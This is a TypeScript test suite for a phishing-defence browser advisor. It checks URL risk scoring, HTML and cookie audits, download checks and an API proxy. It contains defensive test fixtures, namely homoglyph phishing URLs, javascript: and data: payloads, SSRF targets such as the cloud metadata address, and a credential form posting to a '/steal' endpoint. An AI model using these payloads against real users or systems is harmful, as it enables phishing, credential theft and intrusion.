import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { findSandboxSiteByUrl } from '../../data/sandboxSites';
import { loadScanHistory, saveScanHistory } from '../../utils/storage';
import { runBackgroundAgent } from '../agentPipeline';
import { auditCookiesAndConsent } from '../cookieAdvisor';
import { auditDownload } from '../downloadAuditor';
import { auditStaticHtml } from '../htmlStaticAuditor';
import { answerScreenQuestionDeterministically, evaluateVisibleScreenRisk } from '../screenAdvisor';
import { analyzeUrl } from '../urlRiskEngine';

describe('urlRiskEngine — phishing, homoglyph, XSS & SSRF guards', () => {
  it('allows clean official .gov.in portal with safe verdict', () => {
    const res = analyzeUrl('https://sancharsaathi.gov.in/');
    assert.equal(res.riskLevel, 'safe');
    assert.equal(res.verdict, 'visit');
    assert.equal(res.ssrfBlocked, false);
    assert.ok(res.score < 20);
  });

  it('flags Cyrillic homoglyph + brand impersonation + .top TLD as critical', () => {
    const res = analyzeUrl('https://ѕbi-kyc-verify.top/login');
    assert.equal(res.riskLevel, 'critical');
    assert.equal(res.verdict, 'do_not_visit');
    assert.equal(res.rules.some((r) => r.id === 'URL_HOMOGLYPH'), true);
    assert.equal(res.rules.some((r) => r.id === 'URL_RISKY_TLD'), true);
  });

  it('flags @ userinfo spoofing as critical', () => {
    const res = analyzeUrl('https://portal.example.org@evil-cdn.click/refund');
    assert.equal(res.riskLevel, 'critical');
    assert.equal(res.verdict, 'do_not_visit');
    assert.equal(res.rules.some((r) => r.id === 'URL_USERINFO_SPOOF'), true);
  });

  it('blocks dangerous schemes like javascript: and data:', () => {
    const jsRes = analyzeUrl('javascript:alert(document.cookie)');
    assert.equal(jsRes.riskLevel, 'critical');
    assert.equal(jsRes.verdict, 'do_not_visit');
    assert.equal(jsRes.ssrfBlocked, true);

    const dataRes = analyzeUrl('data:text/html,<script>alert(1)</script>');
    assert.equal(dataRes.riskLevel, 'critical');
    assert.equal(dataRes.verdict, 'do_not_visit');
    assert.equal(dataRes.ssrfBlocked, true);
  });

  it('blocks private and loopback hosts for SSRF defense', () => {
    for (const target of [
      'http://127.0.0.1:8080/admin',
      'http://localhost:3000',
      'http://169.254.169.254/latest/meta-data',
      'http://192.168.1.1/',
    ]) {
      const res = analyzeUrl(target);
      assert.equal(res.ssrfBlocked, true);
      assert.equal(res.rules.some((r) => r.id === 'URL_SSRF_PRIVATE_HOST'), true);
    }
  });

  it('caps oversized URLs and survives prototype-pollution tokens safely', () => {
    const huge = `https://example.com/__proto__/constructor/toString/${'a'.repeat(12000)}`;
    const start = performance.now();
    const res = analyzeUrl(huge);
    const elapsed = performance.now() - start;
    assert.equal(res.truncated, true);
    assert.ok(elapsed < 100);
    assert.equal(({} as Record<string, unknown>)['polluted'], undefined);
  });
});

describe('htmlStaticAuditor & cookieAdvisor', () => {
  it('detects insecure credential forms, trackers, and cookie dark patterns without execution', () => {
    const html = `
      <html><head><title>Bank KYC</title>
      <script src="https://connect.facebook.net/en_US/fbevents.js"></script>
      <script>alert(1)</script>
      </head><body>
      <form action="http://198.51.100.4/steal" method="POST"><input type="password" name="pin" /></form>
      <div><input type="checkbox" checked /> Share data with third-party advertising partners <button>Accept All</button></div>
      <a href="http://198.51.100.4/update.apk" download>Install</a>
      </body></html>
    `;
    const audit = auditStaticHtml(html, 'example.com');
    assert.equal(audit.rules.some((r) => r.id === 'HTML_INSECURE_CREDENTIAL_FORM'), true);
    assert.equal(audit.rules.some((r) => r.id === 'HTML_EXECUTABLE_LINK'), true);
    assert.equal(audit.rules.some((r) => r.id === 'HTML_COOKIE_DARK_PATTERN'), true);
    assert.equal(audit.trackerScripts.length, 1);
  });

  it('recommends rejecting non-essential cookies on dark-pattern sites and avoiding high-risk sites', () => {
    const benignUrl = analyzeUrl('https://daily-tech-pulse.example.com/deals');
    const cookieVerdict = auditCookiesAndConsent(
      [
        { name: '_ga', domain: '.example.com', httpOnly: false, secure: true, sameSite: 'Lax', category: 'analytics' },
        { name: '_fbp', domain: '.example.com', httpOnly: false, secure: true, sameSite: 'None', category: 'advertising' },
      ],
      { hasAcceptAll: true, hasRejectAll: false, precheckedMarketing: true, darkPatternDetected: true },
      3,
      benignUrl,
    );
    assert.equal(cookieVerdict.recommendation, 'reject_non_essential');

    const badUrl = analyzeUrl('https://ѕbi-kyc-verify.top/login');
    const avoidVerdict = auditCookiesAndConsent(
      [],
      {
        hasAcceptAll: false,
        hasRejectAll: false,
        precheckedMarketing: false,
        darkPatternDetected: false,
      },
      0,
      badUrl,
    );
    assert.equal(avoidVerdict.recommendation, 'avoid_site');
  });
});

describe('downloadAuditor — Risky Only vs Ask All modes', () => {
  it('flags disguised double extensions and .apk files as critical and pauses', () => {
    const doubleExt = auditDownload(
      'Electricity_Bill_Receipt.pdf.exe',
      'http://mahavitaran-bill-update.xyz/file',
      'application/pdf',
      'risky_only',
    );
    assert.equal(doubleExt.shouldPause, true);
    assert.equal(doubleExt.recommendation, 'cancel_delete');
    assert.equal(doubleExt.rules.some((r) => r.id === 'DL_DOUBLE_EXTENSION'), true);
    assert.equal(doubleExt.rules.some((r) => r.id === 'DL_MIME_MISMATCH'), true);
  });

  it('allows clean PDF in risky_only mode, but pauses it in ask_all mode', () => {
    const riskyMode = auditDownload(
      'Citizen_Cyber_Guide.pdf',
      'https://sancharsaathi.gov.in/guides/Citizen_Cyber_Guide.pdf',
      'application/pdf',
      'risky_only',
    );
    assert.equal(riskyMode.shouldPause, false);
    assert.equal(riskyMode.recommendation, 'allow');

    const askAllMode = auditDownload(
      'Citizen_Cyber_Guide.pdf',
      'https://sancharsaathi.gov.in/guides/Citizen_Cyber_Guide.pdf',
      'application/pdf',
      'ask_all',
    );
    assert.equal(askAllMode.shouldPause, true);
    assert.equal(askAllMode.recommendation, 'confirm_carefully');
  });
});

describe('runBackgroundAgent — end-to-end multi-step trace', () => {
  it('produces complete 5-step trace for sandbox sites and blocks SSRF at step 2', async () => {
    const safeReport = await runBackgroundAgent({ targetUrl: 'https://sancharsaathi.gov.in/' });
    assert.equal(safeReport.verdict, 'visit');
    assert.equal(safeReport.steps.length, 5);
    assert.equal(safeReport.cookieAudit?.recommendation, 'safe_minimal');

    const ssrfReport = await runBackgroundAgent({ targetUrl: 'http://127.0.0.1:8080/internal' });
    assert.equal(ssrfReport.urlAudit.ssrfBlocked, true);
    assert.equal(ssrfReport.steps[1]?.status, 'blocked');
  });

  it('matches Punycode-normalized homoglyph sandbox URLs after Proceed Anyway', () => {
    const raw = 'https://ѕbi-kyc-verify.top/login';
    const punycode = new URL(raw).toString();
    const matched = findSandboxSiteByUrl(punycode);
    assert.equal(matched?.id, 'sbi-homoglyph-phish');
  });
});

describe('screenAdvisor (Wispr floating pill) & tamper-proof storage', () => {
  it('shows green safe signal on safe site and red sign on privacy/phish/download risks', async () => {
    const safeReport = await runBackgroundAgent({ targetUrl: 'https://sancharsaathi.gov.in/' });
    const safeSig = evaluateVisibleScreenRisk({
      addressInput: 'https://sancharsaathi.gov.in/',
      activeUrlAudit: safeReport.urlAudit,
      blockedWarningAudit: null,
      pendingDownload: null,
      report: safeReport,
      activeSite: null,
    });
    assert.equal(safeSig.hasRisk, false);

    const hiAns = answerScreenQuestionDeterministically('hi', {
      addressInput: 'https://sancharsaathi.gov.in/',
      activeUrlAudit: safeReport.urlAudit,
      blockedWarningAudit: null,
      pendingDownload: null,
      report: safeReport,
      activeSite: null,
    });
    assert.ok(hiAns.answer.startsWith('Hi!'));

    const privacyReport = await runBackgroundAgent({ targetUrl: 'https://daily-tech-pulse.example.com/deals' });
    const privacySig = evaluateVisibleScreenRisk({
      addressInput: 'https://daily-tech-pulse.example.com/deals',
      activeUrlAudit: privacyReport.urlAudit,
      blockedWarningAudit: null,
      pendingDownload: null,
      report: privacyReport,
      activeSite: null,
    });
    assert.equal(privacySig.hasRisk, true);
    assert.equal(privacySig.riskKind, 'privacy');

    const cookieAns = answerScreenQuestionDeterministically('What cookies should I accept?', {
      addressInput: 'https://daily-tech-pulse.example.com/deals',
      activeUrlAudit: privacyReport.urlAudit,
      blockedWarningAudit: null,
      pendingDownload: null,
      report: privacyReport,
      activeSite: null,
    });
    assert.ok(cookieAns.answer.includes('Reject Non-Essential'));

    const dlAudit = auditDownload(
      'SBI_KYC_QuickUpdate.apk',
      'http://198.51.100.44/SBI_KYC_QuickUpdate.apk',
      'application/vnd.android.package-archive',
      'risky_only',
    );
    const dlAns = answerScreenQuestionDeterministically('Should I download this?', {
      addressInput: 'https://sancharsaathi.gov.in/',
      activeUrlAudit: safeReport.urlAudit,
      blockedWarningAudit: null,
      pendingDownload: dlAudit,
      report: safeReport,
      activeSite: null,
    });
    assert.ok(dlAns.answer.includes('Cancel & Delete'));
  });

  it('recovers cleanly when localStorage JSON is corrupted or tampered', () => {
    const store = new Map<string, string>();
    (globalThis as unknown as { window: unknown }).window = {
      localStorage: {
        getItem: (k: string) => store.get(k) ?? null,
        setItem: (k: string, v: string) => { store.set(k, v); },
        removeItem: (k: string) => { store.delete(k); },
      },
    };
    store.set('phishguard_scan_history_v1', '{broken json!!!');
    assert.equal(loadScanHistory().length, 0);

    // Reject malformed records while keeping valid ones
    store.set(
      'phishguard_scan_history_v1',
      JSON.stringify([
        { bad: true },
        {
          id: 'scan_1',
          timestamp: Date.now(),
          url: 'https://sancharsaathi.gov.in/',
          hostname: 'sancharsaathi.gov.in',
          combinedScore: 0,
          combinedRisk: 'safe',
          verdict: 'visit',
          topReason: 'Clean check',
        },
      ]),
    );
    const loaded = loadScanHistory();
    assert.equal(loaded.length, 1);
    assert.equal(loaded[0]?.hostname, 'sancharsaathi.gov.in');
    const saved = saveScanHistory(loaded);
    assert.equal(saved.length, 1);
  });
});

describe('api/advise serverless proxy hardening', () => {
  it('rejects non-POST, invalid facts, invalid screenshot base64, and falls back gracefully without key', async () => {
    const adviseMod = require(`${process.cwd()}/api/advise.mjs`) as {
      default: (req: Record<string, unknown>, res: Record<string, unknown>) => Promise<void>;
    };
    const handler = adviseMod.default;

    function mockRes() {
      const headers = new Map<string, string>();
      const state = { statusCode: 200, body: '' };
      return {
        state,
        setHeader: (k: string, v: string) => headers.set(k.toLowerCase(), v),
        end: (chunk: string) => { state.body = chunk; },
        set statusCode(code: number) { state.statusCode = code; },
        get statusCode() { return state.statusCode; },
      };
    }

    // 1. OPTIONS preflight -> 204, GET -> 405
    const resOpts = mockRes();
    await handler({ method: 'OPTIONS', headers: {}, socket: { remoteAddress: '10.0.0.1' } }, resOpts);
    assert.equal(resOpts.state.statusCode, 204);

    const resGet = mockRes();
    await handler({ method: 'GET', headers: {}, socket: { remoteAddress: '10.0.0.1' } }, resGet);
    assert.equal(resGet.state.statusCode, 405);

    // 2. Invalid facts -> 400
    const resBadFacts = mockRes();
    await handler(
      { method: 'POST', headers: {}, socket: { remoteAddress: '10.0.0.2' }, body: { facts: 'not-an-object' } },
      resBadFacts,
    );
    assert.equal(resBadFacts.state.statusCode, 400);

    // 3. Invalid screenshot base64 -> 400
    const resBadImg = mockRes();
    await handler(
      {
        method: 'POST',
        headers: {},
        socket: { remoteAddress: '10.0.0.3' },
        body: { facts: { url: 'https://example.com' }, screenshotBase64Jpeg: '<script>bad</script>' },
      },
      resBadImg,
    );
    assert.equal(resBadImg.state.statusCode, 400);

    // 4. Valid POST with no GEMINI_API_KEY -> graceful available:false fallback
    const prevKey = process.env.GEMINI_API_KEY;
    delete process.env.GEMINI_API_KEY;
    try {
      const resValid = mockRes();
      await handler(
        {
          method: 'POST',
          headers: {},
          socket: { remoteAddress: '10.0.0.4' },
          body: { mode: 'screen_qa', question: 'Is this safe?', facts: { urlScore: 0 } },
        },
        resValid,
      );
      assert.equal(resValid.state.statusCode, 200);
      const parsed = JSON.parse(resValid.state.body) as { available: boolean };
      assert.equal(parsed.available, false);
    } finally {
      if (prevKey !== undefined) process.env.GEMINI_API_KEY = prevKey;
    }
  });
});
